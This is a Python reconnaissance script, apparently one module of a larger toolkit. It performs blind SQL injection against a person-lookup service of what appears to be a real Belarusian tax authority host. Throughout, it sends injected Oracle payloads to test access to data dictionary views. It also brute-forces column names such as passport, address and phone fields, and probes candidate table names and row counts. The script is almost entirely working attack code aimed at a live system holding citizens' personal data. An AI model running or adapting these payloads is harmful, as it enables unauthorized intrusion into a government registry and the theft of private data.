"""Разведка схемы F-14 (findPerson, grp.nalog.gov.by) через слепой канал.

Три шага, все построены на оракуле «условие → //OK / //EX»:

  dict     — доступны ли представления словаря данных (USER_TABLES,
             USER_TAB_COLUMNS, ALL_TABLES) для пользователя приложения;
  columns  — имена колонок внешней таблицы запроса: подставляем имя колонки
             в условие и смотрим, проходит ли SQL (ORA-00904 → EX);
  tables   — имена таблиц-кандидатов и объём данных в них.

    python3 recon.py dict
    python3 recon.py columns
    python3 recon.py tables
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from extract import DATA, count_value, probe_payload, text_value  # noqa: E402

DICT_VIEWS = ['USER_TABLES', 'USER_TAB_COLUMNS', 'ALL_TABLES', 'USER_OBJECTS',
               'USER_SOURCE', 'SYS_CONTEXT']

COLUMN_CANDIDATES = [
    'UNP', 'INN', 'TIN', 'UNP_ID', 'INN_CODE', 'TAX_ID', 'TAXPAYER_ID', 'PAYER_ID',
    'PERSON_ID', 'PERSONA_ID', 'FIZLICO_ID', 'GRP_ID', 'ID', 'ID_PERSON', 'KEY_ID',
    'FIO', 'FIO_NAME', 'NAME', 'NAME_FIO', 'SURNAME', 'PATRONYMIC', 'FAMILIA',
    'NAMES', 'BIRTH_DATE', 'BIRTHDAY', 'PASSPORT', 'PASSPORT_NUMBER', 'ADDRESS',
    'ADRES', 'PHONE', 'TEL', 'STATUS', 'ACTIVE', 'REGION', 'CITY', 'DATES',
]

TABLE_CANDIDATES = [
    'PERSON', 'PERSONS', 'PERSONA', 'PHYSICAL_PERSON', 'FIZLICO', 'FIZLIC', 'FIZLICOS',
    'NP', 'NPS', 'PAYER', 'PAYERS', 'TAXPAYER', 'TAXPAYERS', 'REESTR', 'REGISTER',
    'GRP_PERSON', 'GRP_PAYER', 'SPR', 'SPRAVKA', 'T_PERSON', 'T_PAYER', 'T_FIZLICO',
    'PERSONS_REG', 'REG_PERSON', 'PERSON_DATA', 'PERSON_INFO', 'PHYS', 'CITIZEN',
]


def _run(label, payload, out):
    ok, elapsed, st, size = probe_payload(payload)
    out[label] = {'observed': 'истина' if ok else 'ложь',
                  'seconds': round(elapsed, 2), 'bytes': size, 'payload': payload}
    print('  %-22s %-8s %5.2fs %5d B' % (label, 'истина' if ok else 'ложь', elapsed, size),
          flush=True)
    return ok


def cmd_dict():
    print('== доступность представлений словаря ==')
    out = {}
    for view in DICT_VIEWS:
        if view == 'SYS_CONTEXT':
            payload = "x' OR SYS_CONTEXT('USERENV','CURRENT_SCHEMA') IS NOT NULL --"
        else:
            payload = "x' OR (SELECT %s FROM %s WHERE ROWNUM=1) IS NOT NULL --" % ('1', view)
        _run(view, payload, out)
    return out


def cmd_columns():
    print('== колонки внешней таблицы ==')
    out = {}

    def one(col):
        ok, elapsed, st, size = probe_payload("x' OR %s IS NOT NULL --" % col)
        return col, ok, elapsed, size

    with ThreadPoolExecutor(max_workers=4) as pool:
        for col, ok, elapsed, size in pool.map(one, COLUMN_CANDIDATES):
            out[col] = {'observed': 'истина' if ok else 'ложь',
                        'seconds': round(elapsed, 2), 'bytes': size}
            mark = 'истина' if ok else '     '
            print('  %-18s %-8s %5.2fs %5d B' % (col, mark, elapsed, size), flush=True)
    return out


def cmd_tables():
    print('== таблицы-кандидаты ==')
    out = {}
    wide = ','.join(str(n) for n in
                    [0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 20, 30, 50, 100, 200, 500,
                     1000, 2000, 5000, 10000, 50000, 100000])

    def one(tbl):
        ok, elapsed, st, size = probe_payload("x' OR (SELECT COUNT(*) FROM %s) IN (%s) --" % (tbl, wide))
        return tbl, ok, elapsed, size

    with ThreadPoolExecutor(max_workers=4) as pool:
        for tbl, ok, elapsed, size in pool.map(one, TABLE_CANDIDATES):
            out[tbl] = {'observed': 'истина' if ok else 'ложь',
                        'seconds': round(elapsed, 2), 'bytes': size}
            print('  %-18s %-8s %5.2fs %5d B' % (tbl, 'истина' if ok else '     ', elapsed, size),
                  flush=True)
    return out


def main():
    cmd = sys.argv[1] if len(sys.argv) > 1 else 'dict'
    fn = {'dict': cmd_dict, 'columns': cmd_columns, 'tables': cmd_tables}.get(cmd)
    if not fn:
        print(__doc__)
        return
    out = fn()
    os.makedirs(DATA, exist_ok=True)
    path = os.path.join(DATA, 'recon_%s.json' % cmd)
    with open(path, 'w', encoding='utf8') as fh:
        json.dump({'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
                   'step': cmd, 'results': out}, fh, ensure_ascii=False, indent=1)
    print('записан', path)


if __name__ == '__main__':
    main()
